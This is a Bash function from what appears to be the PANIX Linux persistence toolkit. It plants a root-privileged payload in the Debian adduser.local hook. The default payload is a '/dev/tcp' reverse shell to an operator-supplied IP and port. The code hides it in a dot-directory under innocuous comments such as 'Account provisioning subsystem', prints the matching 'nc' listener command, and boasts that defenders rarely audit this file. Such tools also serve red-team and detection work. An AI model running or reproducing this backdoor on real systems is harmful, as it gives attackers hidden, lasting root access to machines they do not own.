setup_adduser_hook() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# adduser.local user creation hook persistence.
	#
	# /usr/local/sbin/adduser.local is called by adduser(8) after
	# successfully creating a new user account. This is a forward-looking
	# persistence technique: the payload fires when an admin creates
	# a new user ΓÇö a high-value operational event.
	#
	# The script receives: $1=username $2=uid $3=gid $4=home_directory
	#
	# This is different from --skel:
	#   --skel:          seeds FILES into new user home directories
	#   --adduser-hook:  EXECUTES CODE when a user is created
	#   --skel is passive (waits for user to open a shell)
	#   --adduser-hook is immediate (fires during adduser execution)
	#
	# The payload runs with ROOT privileges (adduser runs as root).
	#
	# Root only: /usr/local/sbin/ is owned by root.
	#
	# Primarily Debian/Ubuntu (adduser package). RHEL/Fedora use
	# useradd(8) which does not support .local hooks.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_adduser_hook() {
		echo "Usage: ./panix.sh --adduser-hook [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --adduser-hook --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --adduser-hook --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Test trigger:"
				echo "  sudo adduser --disabled-password --gecos '' testuser123"
				echo "  sudo userdel -r testuser123  # clean up"
				exit 0
				;;
			--help|-h )
				usage_adduser_hook
				exit 0
				;;
			* )
				echo "Invalid option for --adduser-hook: $1"
				echo "Try './panix.sh --adduser-hook --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    /usr/local/sbin/ is owned by root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --adduser-hook --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --adduser-hook --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --adduser-hook --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --adduser-hook --help' for more information."
		exit 1
	fi

	# ================================================================
	# Check for adduser
	# ================================================================
	#
	# On Debian/Ubuntu, adduser(8) is a Perl script that calls
	# /usr/local/sbin/adduser.local after creating a user.
	# On RHEL/Fedora, adduser is a symlink to useradd(8) which
	# does NOT support .local hooks.

	if ! command -v adduser &>/dev/null; then
		echo "[-] Error: adduser not found."
		echo "    This technique requires the Debian/Ubuntu adduser package."
		echo ""
		echo "[*] To install:"
		echo "    Debian/Ubuntu: sudo apt install adduser"
		exit 1
	fi

	# Check if adduser is the Perl version (Debian) or a useradd symlink (RHEL)
	local adduser_path
	adduser_path=$(command -v adduser)
	if file "$adduser_path" 2>/dev/null | grep -qiE 'ELF|executable'; then
		echo "[!] Warning: adduser appears to be a binary (likely useradd symlink)."
		echo "    On RHEL/Fedora, adduser is a symlink to useradd which does"
		echo "    NOT call /usr/local/sbin/adduser.local."
		echo "    This hook will NOT fire on this system."
		echo ""
		echo "    Consider using --skel instead for forward-looking persistence."
		echo ""
		echo "[*] Continuing anyway (hook file will be created for reference)..."
	else
		echo "[*] Detected Debian/Ubuntu-style adduser (Perl script)."
	fi

	# ================================================================
	# Step 1: Create payload script
	# ================================================================

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.adduser-payload"

	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# User account initialization helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# User account initialization helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 2: Create or inject into adduser.local
	# ================================================================
	#
	# /usr/local/sbin/adduser.local is called by adduser(8) with:
	#   $1 = username
	#   $2 = uid
	#   $3 = gid
	#   $4 = home directory
	#
	# The file must be executable (-x check in adduser source).
	#
	# If the file already exists, we append our block (preserving
	# existing functionality). PANIX markers enable clean revert.

	local hook_script="/usr/local/sbin/adduser.local"

	# Ensure /usr/local/sbin/ exists
	mkdir -p /usr/local/sbin

	local hook_block
	read -r -d '' hook_block << 'HOOK_BLOCK' || true

# Account provisioning subsystem # PANIX_ADDUSER_START
_ah_lf="/tmp/.adduser-hook.lock"
_ah_cd=30
_ah_run=1
if [ -f "$_ah_lf" ]; then
    _ah_lt=$(stat -c %Y "$_ah_lf" 2>/dev/null || echo 0)
    _ah_now=$(date +%s)
    if [ $((_ah_now - _ah_lt)) -lt $_ah_cd ] 2>/dev/null; then
        _ah_run=0
    fi
fi
if [ "$_ah_run" -eq 1 ]; then
    touch "$_ah_lf" 2>/dev/null
    nohup setsid /usr/local/lib/.panix/.adduser-payload </dev/null >/dev/null 2>&1 & # PANIX
fi
unset _ah_lf _ah_cd _ah_lt _ah_now _ah_run
# PANIX_ADDUSER_END
HOOK_BLOCK

	if [[ -f "$hook_script" ]]; then
		# File already exists ΓÇö check if already injected
		if grep -q "PANIX_ADDUSER_START" "$hook_script" 2>/dev/null; then
			echo "[!] Already injected into $hook_script ΓÇö skipping."
		else
			cp -p "$hook_script" "${hook_script}.panix.bak"
			echo "[*] Backed up existing $hook_script"
			echo "$hook_block" >> "$hook_script"
			echo "[+] Appended hook block to: $hook_script"
		fi
	else
		# Create new hook script
		cat > "$hook_script" << 'SHEBANG_EOF'
#!/bin/bash
# User account post-creation hook
# Called by adduser(8) after creating a new user.
# Arguments: $1=username $2=uid $3=gid $4=home_directory
SHEBANG_EOF
		echo "$hook_block" >> "$hook_script"
		echo "" >> "$hook_script"
		echo "exit 0" >> "$hook_script"
		echo "[+] Created hook script: $hook_script"
	fi

	# Must be executable for adduser to call it
	chmod 0755 "$hook_script"

	# ================================================================
	# Step 3: Show current hook content
	# ================================================================

	echo ""
	echo "[*] Hook script content:"
	while IFS= read -r line; do
		echo "      $line"
	done < "$hook_script"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] adduser.local hook persistence established!"
	echo "[*] Hook: $hook_script"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: every time 'adduser <username>' is run."
	echo "    The payload fires AFTER the user is created successfully."
	echo "    Runs with ROOT privileges (adduser requires root)."
	echo ""
	echo "[*] This is FORWARD-LOOKING persistence:"
	echo "    - Sits dormant until an admin creates a new user"
	echo "    - User creation is a high-value operational event"
	echo "    - Ideal as a supplementary technique alongside always-on methods"
	echo ""
	echo "[*] Different from --skel:"
	echo "    --skel:          seeds files (runs when new user opens shell)"
	echo "    --adduser-hook:  executes code (runs immediately during adduser)"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (hook script persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - Defenders check cron, systemd, shell profiles"
	echo "    - /usr/local/sbin/adduser.local is almost never audited"
	echo "    - It's a legitimate hook point documented in adduser(8)"
	echo ""
	echo "[*] Compatibility:"
	echo "    - Debian/Ubuntu: fully supported (adduser is a Perl script)"
	echo "    - RHEL/Fedora: NOT supported (adduser is a useradd symlink)"
	echo ""
	echo "[*] To test:"
	echo "    sudo adduser --disabled-password --gecos '' testuser123"
	echo "    sudo userdel -r testuser123  # clean up after testing"
}
